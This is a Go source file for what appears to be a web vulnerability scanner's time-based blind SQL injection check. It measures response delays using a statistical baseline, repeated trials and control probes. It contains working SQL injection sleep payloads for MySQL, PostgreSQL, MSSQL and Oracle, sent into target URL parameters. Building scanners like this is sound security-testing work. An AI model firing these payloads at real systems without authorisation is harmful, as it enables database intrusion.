package checks

// blindsqli.go
//
// S-002 Blind SQL injection (time-based)
// ======================================
//
// A standalone check that detects blind SQL injection by measuring
// response-time deltas induced by database sleep functions. Gated
// behind the aggressive profile because it deliberately spends
// wall-clock time on each target.
//
// Detection strategy
// ------------------
// For each candidate parameter we:
//   1. Collect a baseline of N benign requests and take the median RTT.
//      Median, not mean — a single transient slow request should not
//      poison our baseline.
//   2. For each sleep payload, send it and measure the RTT.
//      Consider it a hit only if injRTT > baseline + sleepSec - tolerance,
//      where tolerance accounts for network jitter + TCP retransmits.
//   3. Confirm by repeating the same payload twice more (total 3 trials).
//      A finding is only raised if the median of the 3 trials still
//      exceeds the threshold. This defeats single-request latency spikes.
//   4. Run a *control* probe with the same payload but sleep=0 seconds
//      and confirm it returns close to baseline. This rules out
//      false positives where the mere presence of SQL-looking text
//      slows the application down.
//
// Why a separate check from S-001
// -------------------------------
// The existing SQLInjection check has a `timeBasedConfirm` helper, but
// it's a single-trial confirmation used only to upgrade a finding from
// "suspected" to "verified" after another signal already fired. That
// design is too conservative for targets that have NO error messages
// and NO differential signal — blind-only targets need a dedicated
// pass that tries to trigger timing from scratch.
//
// Safety
// ------
//   * Only enabled under the aggressive profile.
//   * Uses a short sleep (default 3 seconds) to minimise target impact.
//   * Bounded by the scan's global --timeout and --max-requests budget.
//   * Returns at most one finding per (endpoint, parameter).

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"sort"
	"strings"
	"time"

	"github.com/Zer0Daemon/tachyon/internal/engine"
	"github.com/Zer0Daemon/tachyon/internal/httpx"
	"github.com/Zer0Daemon/tachyon/types"
)

type BlindSQLi struct {
	// SleepSeconds is the target sleep duration in seconds. 3 is a
	// sensible default — clearly above jitter, still polite.
	SleepSeconds int
}

func NewBlindSQLi() *BlindSQLi {
	return &BlindSQLi{SleepSeconds: 3}
}

func (b *BlindSQLi) ID() string   { return "S-002" }
func (b *BlindSQLi) Name() string { return "Blind SQLi (time-based)" }
func (b *BlindSQLi) Description() string {
	return "Detects blind SQL injection via response-time deltas from DB sleep functions"
}

// sleepPayloads returns parameterised sleep payloads for the four major
// RDBMS families. %d is substituted with the configured sleep duration.
func (b *BlindSQLi) sleepPayloads() []string {
	n := b.SleepSeconds
	return []string{
		// MySQL / MariaDB
		fmt.Sprintf("' OR SLEEP(%d)-- -", n),
		fmt.Sprintf("1' AND SLEEP(%d) AND '1'='1", n),
		fmt.Sprintf("\" OR SLEEP(%d)-- -", n),
		// PostgreSQL
		fmt.Sprintf("';SELECT pg_sleep(%d)--", n),
		fmt.Sprintf("'||pg_sleep(%d)||'", n),
		// MSSQL
		fmt.Sprintf("';WAITFOR DELAY '0:0:%d'--", n),
		fmt.Sprintf("1;WAITFOR DELAY '0:0:%d'--", n),
		// Oracle
		fmt.Sprintf("' AND DBMS_PIPE.RECEIVE_MESSAGE(CHR(65),%d)--", n),
		// Generic numeric context
		fmt.Sprintf("1 AND SLEEP(%d)", n),
	}
}

// controlPayloads mirror sleepPayloads but with sleep=0. Used to verify
// that the payload itself isn't just slowing things down due to parsing
// or app-level logic.
func (b *BlindSQLi) controlPayloads() []string {
	return []string{
		"' OR SLEEP(0)-- -",
		"';SELECT pg_sleep(0)--",
		"';WAITFOR DELAY '0:0:0'--",
		"1 AND SLEEP(0)",
	}
}

func (b *BlindSQLi) Run(ctx context.Context, client *httpx.Client, ep engine.Endpoint) ([]types.Finding, []engine.Endpoint, error) {
	base, err := url.Parse(ep.URL)
	if err != nil {
		return nil, nil, nil
	}

	params := ExtractParams(base)
	if len(params) == 0 {
		return nil, nil, nil
	}

	// Establish baseline. 7 samples gives us a stable median AND a
	// usable MAD estimate (3 samples is the absolute floor for MAD to
	// mean anything; 7 keeps the request budget sane while leaving
	// headroom for 2–3 transient failures).
	baseline := b.measureBaseline(ctx, client, base, 7)
	if baseline.count < 3 {
		return nil, nil, nil // could not establish — abort quietly
	}

	// Threshold: injMedian >= baseline + sleep - tolerance. Tolerance
	// is the larger of a floor (1.5s, absorbs fixed overhead like TLS
	// handshake jitter) and 4×MAD (scales with the target's actual
	// noise profile — a slow or flaky target gets a proportionally
	// wider band so we don't flag natural latency spikes).
	sleepDur := time.Duration(b.SleepSeconds) * time.Second
	tolerance := 1500 * time.Millisecond
	if adaptive := 4 * baseline.mad; adaptive > tolerance {
		tolerance = adaptive
	}
	threshold := baseline.median + sleepDur - tolerance

	for _, p := range params {
		for _, payload := range b.sleepPayloads() {
			if f := b.tryTimingPayload(ctx, client, base, p, payload, baseline, threshold); f != nil {
				return []types.Finding{*f}, nil, nil
			}
			// Budget guard: check context each outer iteration.
			if err := ctx.Err(); err != nil {
				return nil, nil, nil
			}
		}
	}
	return nil, nil, nil
}

// baselineStats captures the noise profile of a set of benign probes
// so the threshold can scale with the target's actual jitter instead
// of a fixed assumption. median is the central RTT; mad is the median
// absolute deviation (robust spread estimator — less fooled by one
// slow sample than stddev); count is the number of successful probes.
type baselineStats struct {
	median time.Duration
	mad    time.Duration
	count  int
}

// measureBaseline returns the median + MAD of n benign probes to the
// endpoint. Returns a zero-count struct if too many requests failed.
func (b *BlindSQLi) measureBaseline(ctx context.Context, client *httpx.Client, base *url.URL, n int) baselineStats {
	samples := make([]time.Duration, 0, n)
	for i := 0; i < n; i++ {
		u := *base
		q := u.Query()
		q.Set("_tachyon", randomHex(6))
		u.RawQuery = q.Encode()
		start := time.Now()
		rsp, err := client.Get(ctx, u.String())
		if err != nil || rsp == nil {
			continue
		}
		samples = append(samples, time.Since(start))
	}
	if len(samples) < 3 {
		return baselineStats{}
	}
	med := median(samples)
	devs := make([]time.Duration, len(samples))
	for i, s := range samples {
		d := s - med
		if d < 0 {
			d = -d
		}
		devs[i] = d
	}
	return baselineStats{
		median: med,
		mad:    median(devs),
		count:  len(samples),
	}
}

// tryTimingPayload runs a single payload against a single parameter.
// Returns a finding only after a 3-trial confirmation + a zero-sleep
// control check.
func (b *BlindSQLi) tryTimingPayload(
	ctx context.Context,
	client *httpx.Client,
	base *url.URL,
	p Param, payload string,
	baseline baselineStats, threshold time.Duration,
) *types.Finding {
	// Trial 1 — quick filter. If the first shot doesn't exceed the
	// threshold we bail; making every payload pay for 3 trials would
	// blow the scan budget on healthy targets.
	rtt1, rsp1, ok := b.timeOneRequest(ctx, client, base, p, payload)
	if !ok || rtt1 < threshold {
		return nil
	}

	// Trials 2 and 3 — confirmation. Collect into a growing slice so
	// the adaptive extension below can fold more samples into the
	// same median without re-running the earlier ones.
	rtt2, _, ok2 := b.timeOneRequest(ctx, client, base, p, payload)
	rtt3, _, ok3 := b.timeOneRequest(ctx, client, base, p, payload)
	if !ok2 || !ok3 {
		return nil
	}
	rtts := []time.Duration{rtt1, rtt2, rtt3}
	med := median(rtts)
	if med < threshold {
		return nil
	}

	// Adaptive re-probe: if the median is only barely above threshold
	// (within one noise-band), the decision is statistically weak —
	// a single unlucky slow request anywhere in those three trials
	// can push a non-vulnerable response over the line. Collect two
	// more samples; a real SQLi sleep stays above threshold, jitter
	// averages back down.
	noiseBand := 2 * baseline.mad
	if noiseBand < 750*time.Millisecond {
		noiseBand = 750 * time.Millisecond
	}
	if med < threshold+noiseBand {
		for i := 0; i < 2; i++ {
			if ctx.Err() != nil {
				return nil
			}
			rtt, _, ok := b.timeOneRequest(ctx, client, base, p, payload)
			if !ok {
				continue
			}
			rtts = append(rtts, rtt)
		}
		med = median(rtts)
		if med < threshold {
			return nil
		}
	}

	// Control: send a matching zero-sleep payload; if THAT is also slow,
	// the app is slow for payload-parsing reasons unrelated to SQL sleep.
	for _, ctrl := range b.controlPayloads() {
		if !sameDialect(payload, ctrl) {
			continue
		}
		ctrlRTT, _, ok := b.timeOneRequest(ctx, client, base, p, ctrl)
		if ok && ctrlRTT > baseline.median+1500*time.Millisecond+2*baseline.mad {
			// Control was also slow — not a clean time-based SQLi signal.
			return nil
		}
		break
	}

	u := *base
	q := u.Query()
	q.Set(p.Name, payload)
	q.Set("_tachyon", randomHex(6))
	u.RawQuery = q.Encode()

	snippet := ""
	if rsp1 != nil {
		snippet = firstMatchSnippet(strings.ToLower(string(rsp1.Body)), 200)
	}

	return &types.Finding{
		VulnerabilityID: "S-002",
		Severity:        "CRITICAL",
		Description:     fmt.Sprintf("Blind SQLi (time-based) at %s (Param: %s)", base.String(), p.Name),
		Remediation:     "Use parameterised queries/prepared statements. Never concatenate user input into SQL.",
		Request:         types.ScanRequest{URL: u.String(), Method: http.MethodGet},
		Verification: types.Verification{
			Status:     "verified",
			Confidence: 0.93,
			Method:     "time-based+median+control+mad",
		},
		Evidence: []types.Evidence{{
			URL:     u.String(),
			Snippet: snippet,
			Notes: fmt.Sprintf(
				"param=%s base_median=%s base_mad=%s threshold=%s trials=%d median=%s",
				p.Name, baseline.median, baseline.mad, threshold, len(rtts), med,
			),
		}},
	}
}

// timeOneRequest sends a GET with the payload in a parameter and
// returns the measured wall-clock RTT.
func (b *BlindSQLi) timeOneRequest(
	ctx context.Context,
	client *httpx.Client,
	base *url.URL,
	p Param, payload string,
) (time.Duration, *httpx.Response, bool) {
	u := *base
	q := u.Query()
	q.Set(p.Name, payload)
	q.Set("_tachyon", randomHex(6))
	u.RawQuery = q.Encode()

	start := time.Now()
	rsp, err := client.Get(ctx, u.String())
	rtt := time.Since(start)
	if err != nil || rsp == nil {
		return 0, nil, false
	}
	return rtt, rsp, true
}

// median returns the median of a slice of durations.
func median(d []time.Duration) time.Duration {
	if len(d) == 0 {
		return 0
	}
	cp := make([]time.Duration, len(d))
	copy(cp, d)
	sort.Slice(cp, func(i, j int) bool { return cp[i] < cp[j] })
	mid := len(cp) / 2
	if len(cp)%2 == 1 {
		return cp[mid]
	}
	return (cp[mid-1] + cp[mid]) / 2
}

// sameDialect returns true if two payloads look like they target the
// same SQL dialect. Used to pick a control payload that matches.
func sameDialect(a, b string) bool {
	dialect := func(s string) string {
		s = strings.ToUpper(s)
		switch {
		case strings.Contains(s, "PG_SLEEP"):
			return "postgres"
		case strings.Contains(s, "WAITFOR DELAY"):
			return "mssql"
		case strings.Contains(s, "DBMS_PIPE"):
			return "oracle"
		case strings.Contains(s, "SLEEP("):
			return "mysql"
		}
		return "unknown"
	}
	da, db := dialect(a), dialect(b)
	return da == db && da != "unknown"
}
